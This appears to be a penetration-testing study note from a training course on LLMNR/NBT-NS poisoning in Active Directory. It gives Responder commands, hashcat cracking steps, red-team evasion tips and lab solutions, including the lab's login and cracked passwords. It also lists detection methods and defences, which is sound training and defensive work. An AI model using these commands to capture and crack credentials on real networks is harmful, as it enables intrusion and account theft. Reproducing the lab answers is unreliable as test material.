---
tags:
  - cpts
  - penetration-testing
  - active-directory-enumeration

date: "{{DATE}}"
status: complete
difficulty: intermediate

---
---
tags:
  - cpts
  - active-directory
  - llmnr
  - nbt-ns
  - responder
  - man-in-the-middle
  - hash-cracking
date: "2026-08-14"
status: complete
difficulty: intermediate
---

# 🕸️ LLMNR/NBT-NS Poisoning from Linux

> [!ABSTRACT] Overview
> This section covers **Man-in-the-Middle (MITM) attacks** on Link-Local Multicast Name Resolution (LLMNR) and NetBIOS Name Service (NBT-NS) broadcasts to capture domain credentials and establish a foothold.
> 
> **Attack Goals:**
> - Capture NetNTLMv2 hashes from network traffic.
> - Crack hashes offline to obtain cleartext passwords.
> - Gain initial domain foothold with valid credentials.

---

## 📡 LLMNR & NBT-NS Protocol Primer

> [!INFO] What are LLMNR & NBT-NS?
> Microsoft Windows components that serve as **alternate name resolution methods** when DNS fails.
> 
> **LLMNR (Link-Local Multicast Name Resolution):**
> - **Purpose:** Host identification when DNS fails.
> - **Port:** 5355/UDP.
> - **Behavior:** Broadcasts to all hosts on the local network.
> - **Based on:** DNS format.
> 
> **NBT-NS (NetBIOS Name Service):**
> - **Purpose:** System identification by NetBIOS name.
> - **Port:** 137/UDP.
> - **Behavior:** Used when LLMNR fails.
> - **Function:** Local network name resolution.

> [!ATTENTION] The Core Vulnerability
> **ANY host on the network can reply** to LLMNR/NBT-NS requests! This fundamental design flaw allows an attacker to respond to broadcast queries and steal authentication attempts.

> [!INFO] Attack Flow Example
> ```text
> 1. User mistypes: \\printer01.inlanefreight.local (instead of \\print01)
>    ↓
> 2. DNS server responds: "Host unknown"
>    ↓  
> 3. Host broadcasts: "Anyone know \\printer01.inlanefreight.local?"
>    ↓
> 4. Attacker responds: "Yes, that's me!" (POISONING)
>    ↓
> 5. Host sends authentication: Username + NTLMv2 hash
>    ↓
> 6. Attacker captures hash for offline cracking
> ```
> 
> **Technical Details:**
> - **Spoofing:** Pretend to be the requested host.
> - **Capture:** NetNTLM authentication attempts.
> - **Result:** Username + NTLMv2 password hash.
> - **Follow-up:** Offline brute force or SMB relay.

---

## 🛠️ Tools for LLMNR/NBT-NS Poisoning

> [!CHECK] Tool Comparison
> | Tool | Description | Platform |
> |---|---|---|
> | **Responder** | Purpose-built LLMNR/NBT-NS poisoning tool | Linux/Windows |
> | **Inveigh** | Cross-platform MITM platform | PowerShell/C# |
> | **Metasploit** | Built-in scanners and spoofing modules | Multi-platform |
> 
> **Supported Protocols (All Tools):**
> - LLMNR, DNS, MDNS, NBNS
> - DHCP, ICMP, HTTP, HTTPS
> - SMB, LDAP, WebDAV, Proxy Auth
> 
> **Responder Additional Support:**
> - MSSQL, DCE-RPC, FTP, POP3, IMAP, SMTP auth

---

## 🔥 Responder Tool Usage

> [!EXAMPLE] Basic Commands
> ```bash
> # View help options
> responder -h
> 
> # Passive analysis mode (reconnaissance only - NO poisoning)
> sudo responder -I ens224 -A
> 
> # Active poisoning (default mode)
> sudo responder -I ens224
> 
> # Recommended flags for maximum effectiveness (WPAD + Fingerprint)
> sudo responder -I ens224 -wf
> 
> # Run in background while doing other enum
> sudo responder -I ens224 -wf &
> ```

> [!CHECK] Key Responder Flags
> | Flag | Function | Notes |
> |---|---|---|
> | `-I` | Network interface | Required (or use IP with `-i`) |
> | `-A` | Analyze mode | Passive listening only (safe for recon) |
> | `-w` | WPAD rogue proxy | Captures HTTP requests via proxy |
> | `-f` | Fingerprint | OS version detection |
> | `-r` | NetBIOS wredir | ⚠️ May break network functionality |
> | `-v` | Verbose | Increased output |
> | `-F` | Force WPAD auth | May cause login prompts |
> | `-P` | Proxy auth | Force NTLM/Basic authentication |

> [!ATTENTION] Required Network Ports
> Responder needs these ports available to function correctly:
> ```text
> UDP: 137, 138, 53, 389, 1434, 5355, 5353
> TCP: 389, 1433, 80, 135, 139, 445, 21, 3141, 25, 110, 587, 3128
> ```
> *If a port is in use by another service, Responder will fail to start or capture traffic on that protocol.*

---

## 💾 Capturing Hashes with Responder

> [!EXAMPLE] Starting a Capture Session
> ```bash
> # Recommended flags for maximum effectiveness
> sudo responder -I ens224 -wf
> ```

> [!INFO] Hash Storage Locations
> Log files are stored in: `/usr/share/responder/logs/`
> 
> **Naming convention:** `(MODULE_NAME)-(HASH_TYPE)-(CLIENT_IP).txt`
> 
> **Examples:**
> ```text
> SMB-NTLMv2-SSP-172.16.5.25.txt
> HTTP-NTLMv2-172.16.5.200.txt  
> Proxy-Auth-NTLMv2-172.16.5.200.txt
> ```

> [!EXAMPLE] Log Directory Contents
> ```bash
> ls /usr/share/responder/logs/
> 
> Analyzer-Session.log                # Analysis mode logs
> Responder-Session.log              # Main session log
> Config-Responder.log               # Configuration changes
> Poisoners-Session.log              # Poisoning attempts
> SMB-NTLMv2-SSP-172.16.5.25.txt   # Captured SMB hash
> HTTP-NTLMv2-172.16.5.200.txt     # Captured HTTP hash
> ```

---

## 🔓 Hash Cracking with Hashcat

> [!ATTENTION] Identifying Hash Type
> **NetNTLMv2 hashes** are the most common output from Responder:
> - **Hashcat mode:** `5600`
> - **Critical:** Cannot be used for Pass-the-Hash (must crack first).
> - **Format:** Long string with multiple colons.

> [!EXAMPLE] Basic Hashcat Cracking
> ```bash
> # Crack NetNTLMv2 hash with rockyou
> hashcat -m 5600 captured_hash.txt /usr/share/wordlists/rockyou.txt
> 
> # With optimizations (faster, less compatible)
> hashcat -m 5600 captured_hash.txt /usr/share/wordlists/rockyou.txt -O
> 
> # Show cracked hashes
> hashcat -m 5600 captured_hash.txt --show
> 
> # Extract just the password (field 6)
> hashcat -m 5600 hash_file.txt --show | cut -d: -f6
> ```

> [!QUOTE] Example Successful Crack
> ```text
> # Input hash file content
> FOREND::INLANEFREIGHT:4af70a79938ddf8a:0f85ad1e80baa52d732719dbf62c34cc:...
> 
> # Hashcat output
> Session..........: hashcat
> Status...........: Cracked
> Hash.Name........: NetNTLMv2
> Hash.Target......: FOREND::INLANEFREIGHT:4af70a79938ddf8a:0f85ad1e80ba...
> Time.Started.....: Mon Feb 28 15:20:30 2022 (11 secs)
> Speed.#1.........: 1086.9 kH/s
> Recovered........: 1/1 (100.00%) Digests
> Result...........: Klmcargo2
> ```

---

## 🚀 Advanced Techniques

> [!EXAMPLE] WPAD Poisoning
> Web Proxy Auto-Discovery captures HTTP traffic. Highly effective in large organizations using Internet Explorer auto-detect.
> ```bash
> # Enable WPAD rogue proxy
> sudo responder -I ens224 -w
> ```

> [!INFO] Multi-Protocol Capture
> Responder captures multiple authentication types simultaneously:
> - **SMB:** File share access attempts.
> - **HTTP:** Web authentication.
> - **LDAP:** Directory service queries.
> - **Proxy:** Browser proxy authentication.

> [!CHECK] Operational Best Practices
> - **Run continuously** during assessment (background with `&` or `tmux`).
> - **Monitor multiple interfaces** if available.
> - **Combine with other techniques** (e.g., password spraying while Responder runs).

---

## 🧪 Lab Exercises & Solutions

> [!INFO] Lab Environment
> - **Target:** 10.129.226.51 (ACADEMY-EA-ATTACK01)
> - **Credentials:** `htb-student:HTB_@cademy_stdnt!`
> - **Network:** Internal AD environment

> [!SUCCESS] Question 1: Capture Hash for User Starting with 'b'
> **Task:** Run Responder and obtain hash for user account starting with letter 'b'.
> 
> **Solution:**
> ```bash
> # SSH to attack host
> ssh htb-student@10.129.226.51
> 
> # Start Responder
> sudo responder -I ens224 -wf
> 
> # Wait for traffic (may need to wait or generate activity)
> # Check logs for captured hashes
> ls /usr/share/responder/logs/
> 
> # Look for hashes with usernames starting with 'b'
> grep -r "^[bB]" /usr/share/responder/logs/*.txt
> ```
> **✅ Answer:** `backupagent`

> [!SUCCESS] Question 2: Crack the Previous Hash
> **Task:** Crack the hash for the `backupagent` account.
> 
> **Solution:**
> ```bash
> # Find the hash file for backupagent
> ls /usr/share/responder/logs/ | grep -i backup
> 
> # Crack with Hashcat (Mode 5600 for NetNTLMv2)
> hashcat -m 5600 /usr/share/responder/logs/SMB-NTLMv2-SSP-*.txt /usr/share/wordlists/rockyou.txt
> 
> # Show cracked result
> hashcat -m 5600 /usr/share/responder/logs/SMB-NTLMv2-SSP-*.txt --show
> ```
> **✅ Answer:** `h1backup55`

> [!SUCCESS] Question 3: Capture and Crack Hash for User 'wley'
> **Task:** Obtain NTLMv2 hash for user `wley` and crack it.
> 
> **Solution:**
> ```bash
> # Continue running Responder (or restart)
> sudo responder -I ens224 -wf
> 
> # Wait for wley user activity (monitor logs)
> tail -f /usr/share/responder/logs/Responder-Session.log
> 
> # Once captured, crack the hash
> hashcat -m 5600 /usr/share/responder/logs/*wley*.txt /usr/share/wordlists/rockyou.txt
> 
> # View result
> hashcat -m 5600 /usr/share/responder/logs/*wley*.txt --show
> ```
> **✅ Answer:** `transporter@4`

---

## 🛡️ Detection and Evasion

> [!CHECK] Blue Team Detection Methods
> - **Network monitoring:** Look for unusual multicast traffic patterns.
> - **DNS logging:** Monitor for failed resolution attempts followed by authentication.
> - **Authentication monitoring:** Alert on rapid NTLM hash attempts from single hosts.
> - **Network segmentation:** Limit broadcast domains to reduce attack surface.

> [!ATTENTION] Red Team Evasion Techniques
> - **Selective poisoning:** Target specific high-value hosts rather than broadcasting to everyone.
> - **Time-based attacks:** Poison during business hours when users are active and mistyping is more likely.
> - **Protocol selection:** Focus on less monitored protocols (e.g., HTTP auth instead of SMB).
> - **Legitimate-looking responses:** Match the network's naming scheme to avoid raising suspicion.

---

## 🚨 Common Issues & Troubleshooting

> [!WARNING] Responder Not Capturing Hashes
> **Check:**
> 1. **Network interface** is correct (`-I ens224`).
> 2. **Ports are available** (kill conflicting services like `smbd` or `apache2`).
> 3. **Network activity** exists (users must be accessing resources).
> 4. **Permissions** (must run as `root`/`sudo`).

> [!WARNING] Hashcat Not Cracking
> **Considerations:**
> 1. **Hash format** is correct (mode `5600` for NetNTLMv2).
> 2. **Wordlist path** is valid (`/usr/share/wordlists/rockyou.txt`).
> 3. **Hardware capabilities** (GPU significantly faster than CPU).
> 4. **Password complexity** (may need larger wordlists or rules).

> [!DANGER] Network Impact
> **Potential issues:**
> - **Service disruption** from poisoned responses (users unable to connect to legitimate shares).
> - **Network instability** if using the `-r` (NetBIOS wredir) flag.
> - **Alerting** security teams to testing activity (unusual auth attempts).

---

## ⚡ Quick Reference Commands

> [!EXAMPLE] Responder Operations
> ```bash
> # Passive analysis (safe for recon)
> sudo responder -I ens224 -A
> 
> # Active poisoning (standard)
> sudo responder -I ens224
> 
> # Active poisoning (WPAD + Fingerprint - recommended)
> sudo responder -I ens224 -wf
> 
> # Check logs
> ls /usr/share/responder/logs/
> tail -f /usr/share/responder/logs/Responder-Session.log
> ```

> [!EXAMPLE] Hash Processing
> ```bash
> # Crack NetNTLMv2 hashes
> hashcat -m 5600 hash_file.txt /usr/share/wordlists/rockyou.txt
> 
> # Show cracked hashes
> hashcat -m 5600 hash_file.txt --show
> 
> # Extract just the password
> hashcat -m 5600 hash_file.txt --show | cut -d: -f6
> ```

> [!EXAMPLE] Log Analysis
> ```bash
> # Find specific usernames
> grep -r "USERNAME" /usr/share/responder/logs/
> 
> # Count captured hashes
> ls /usr/share/responder/logs/*.txt | wc -l
> 
> # View hash contents
> cat /usr/share/responder/logs/SMB-NTLMv2-SSP-*.txt
> ```

---

## 🔑 Key Takeaways

> [!TLDR] Summary
> **Attack Value:**
> - **Low technical barrier** to entry.
> - **High success rate** in many environments (users frequently mistype share names).
> - **Provides domain foothold** for further attacks.
> - **Passive collection** can run while performing other enumeration tasks.
> 
> **Defensive Recommendations:**
> 1. **Disable LLMNR/NBT-NS** where possible via GPO.
> 2. **Implement network segmentation** to limit broadcast domains.
> 3. **Monitor authentication patterns** for anomalies.
> 4. **Use strong password policies** (25+ chars for service accounts).
> 5. **Deploy SMB signing** to prevent relay attacks.
> 
> **Operational Tips:**
> - **Start early** in assessment (passive collection with `-A`).
> - **Run continuously** during testing (background process).
> - **Combine with enumeration** activities for maximum coverage.
> - **Prioritize hash cracking** based on enumeration results (target Domain Admins first).